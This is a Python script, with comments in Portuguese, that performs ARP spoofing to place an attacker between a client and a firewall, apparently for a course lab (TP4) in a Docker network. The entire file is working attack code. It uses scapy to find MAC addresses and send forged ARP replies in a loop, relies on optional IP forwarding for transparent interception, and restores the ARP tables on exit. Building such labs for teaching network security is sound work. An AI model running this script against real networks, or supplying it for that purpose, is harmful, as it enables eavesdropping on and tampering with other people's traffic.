#!/usr/bin/env python3
"""ARP spoofing (MITM) para a topologia do TP4.

Envenena as tabelas ARP do cliente e da firewall para que ambos entreguem os
pacotes ao atacante. Ao sair (Ctrl+C), repõe as tabelas ARP corretas.

O ip_forward é OPCIONAL: com ele o atacante reencaminha o tráfego (MITM
transparente) e a sessão sobrevive; sem ele o tráfego pára no atacante. Nota: o
`sysctl -w net.ipv4.ip_forward=1` abaixo pode falhar com "read-only" se o serviço
`atacante` do docker-compose.yml não tiver `sysctls: [net.ipv4.ip_forward=1]`.

Uso (dentro do container atacante, 10.44.10.20):
    sysctl -w net.ipv4.ip_forward=1    # opcional (MITM transparente)
    python3 /ataques/arp_spoof.py --cliente 10.44.10.10 --gateway 10.44.10.254 --iface eth0
"""

from scapy.all import ARP, Ether, send, srp
import argparse
import sys
import time


def mac_de(ip, iface):
    """Descobre o MAC de um IP com pedidos ARP."""
    for _ in range(5):
        ans, _ = srp(
            Ether(dst="ff:ff:ff:ff:ff:ff") / ARP(pdst=ip),
            timeout=2, iface=iface, verbose=0,
        )
        for _, r in ans:
            return r.hwsrc
        time.sleep(0.5)
    return None


def envenenar(alvo_ip, alvo_mac, falso_ip):
    """Diz ao alvo que falso_ip está no nosso MAC."""
    send(ARP(op=2, pdst=alvo_ip, hwdst=alvo_mac, psrc=falso_ip), verbose=0)


def restaurar(ip1, mac1, ip2, mac2):
    """Repõe os MACs reais em cada lado."""
    for _ in range(5):
        send(ARP(op=2, pdst=ip1, hwdst=mac1, psrc=ip2, hwsrc=mac2), verbose=0)
        send(ARP(op=2, pdst=ip2, hwdst=mac2, psrc=ip1, hwsrc=mac1), verbose=0)


def main():
    ap = argparse.ArgumentParser(description="ARP spoofing MITM (TP4)")
    ap.add_argument("--cliente", default="10.44.10.10", help="IP do cliente")
    ap.add_argument("--gateway", default="10.44.10.254", help="IP da firewall (gateway)")
    ap.add_argument("--iface", default="eth0", help="interface do atacante")
    ap.add_argument("--intervalo", type=float, default=2.0, help="segundos entre reenvios")
    args = ap.parse_args()

    print("A descobrir MACs...")
    mac_cli = mac_de(args.cliente, args.iface)
    mac_gw = mac_de(args.gateway, args.iface)
    if not mac_cli or not mac_gw:
        print("ERRO: não consegui o MAC do cliente ou do gateway. "
              "Confirma os IPs e que estás na rede certa.", file=sys.stderr)
        sys.exit(1)
    print("cliente {} -> {}".format(args.cliente, mac_cli))
    print("gateway {} -> {}".format(args.gateway, mac_gw))
    print("A envenenar (Ctrl+C para parar e repor)...")

    try:
        while True:
            envenenar(args.cliente, mac_cli, args.gateway)
            envenenar(args.gateway, mac_gw, args.cliente)
            time.sleep(args.intervalo)
    except KeyboardInterrupt:
        print("\nA repor as tabelas ARP...")
        restaurar(args.cliente, mac_cli, args.gateway, mac_gw)
        print("Feito.")


if __name__ == "__main__":
    main()
